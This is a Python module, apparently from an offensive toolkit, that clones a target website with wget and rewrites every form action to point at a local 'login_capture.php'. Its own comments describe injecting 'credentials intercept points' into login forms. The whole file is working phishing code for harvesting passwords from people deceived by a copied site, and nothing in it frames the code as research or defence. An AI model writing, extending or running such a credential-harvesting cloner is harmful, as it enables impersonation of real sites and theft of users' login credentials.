# modules/site_cloner.py
import os
import subprocess
import re
from modules.logger import log_to_report

def run_site_cloner(target_url):
    """
    Identical Site Cloner Controller.
    Uses native system mirroring utilities to clone target web pages
    and injects custom credentials intercept points into form actions.
    """
    if not target_url:
        print("\n\033[91m[!] Error: No target URL configured for the cloner loop.\033[0m")
        return

    # Clean the input URL structure
    if not target_url.startswith("http://") and not target_url.startswith("https://"):
        target_url = "https://" + target_url

    os.system('cls' if os.name == 'nt' else 'clear')
    print("\033[95m┌────────────────────────────────────────┐\033[0m")
    print("\033[95m│         🎣 IDENTICAL SITE CLONER       │\033[0m")
    print("\033[95m└────────────────────────────────────────┘\033[0m")
    print(f"  Target URL Source: \033[93m{target_url}\033[0m\n")

    storage_dir = "cloned_web_assets"
    if not os.path.exists(storage_dir):
        os.makedirs(storage_dir)

    print("\033[94m[*] Stage 1: Mirroring site components (HTML, CSS, Assets)...\033[0m")
    
    # Execution command utilizing native system web grabbers
    # -E adds appropriate file extensions, -k converts links for local viewing
    # -p downloads all requisite page requirements (images, styling)
    clone_cmd = [
        "wget", 
        "--no-check-certificate",
        "-E", "-k", "-p",
        "-P", storage_dir,
        target_url
    ]

    try:
        # Run process safely silencing raw multi-line terminal noise
        result = subprocess.run(clone_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=30)
        
        print("\033[92m[+] Mirroring phase completed successfully.\033[0m")
        print("\033[94m[*] Stage 2: Injecting capture intercept hooks into login elements...\033[0m")

        # Hunt for the downloaded HTML index file to apply modifications
        index_file_path = None
        for root, dirs, files in os.walk(storage_dir):
            for file in files:
                if file.endswith(".html") or file.endswith(".htm"):
                    index_file_path = os.path.join(root, file)
                    break
            if index_file_path:
                break

        if not index_file_path:
            print("  \033[91m[-] Warning: Index file location could not be calculated. Injection bypassed.\033[0m")
            return

        # Read content and apply string action transformations via Regex
        with open(index_file_path, "r", encoding="utf-8", errors="ignore") as f:
            html_content = f.read()

        # Swap valid external submit attributes over to our local processing file server gateway
        modified_content = re.sub(
            r'action=["\'][^"\']*["\']', 
            'action="/login_capture.php"', 
            html_content, 
            flags=re.IGNORECASE
        )

        with open(index_file_path, "w", encoding="utf-8") as f:
            f.write(modified_content)

        print(f"  \033[92m[+] Intercept hooks successfully compiled inside layout matrix.\033[0m")
        print(f"  └── Main Vector Output: \033[96m{index_file_path}\033[0m")
        
        log_to_report("site_cloner", target_url, f"Generated identical site clone layout map: {index_file_path}")

    except subprocess.TimeoutExpired:
        print("  \033[91m[-] Error: Web request transmission sequence timed out.\033[0m")
    except Exception as e:
        print(f"  \033[91m[-] Deployment script failed: {str(e)[:40]}\033[0m")
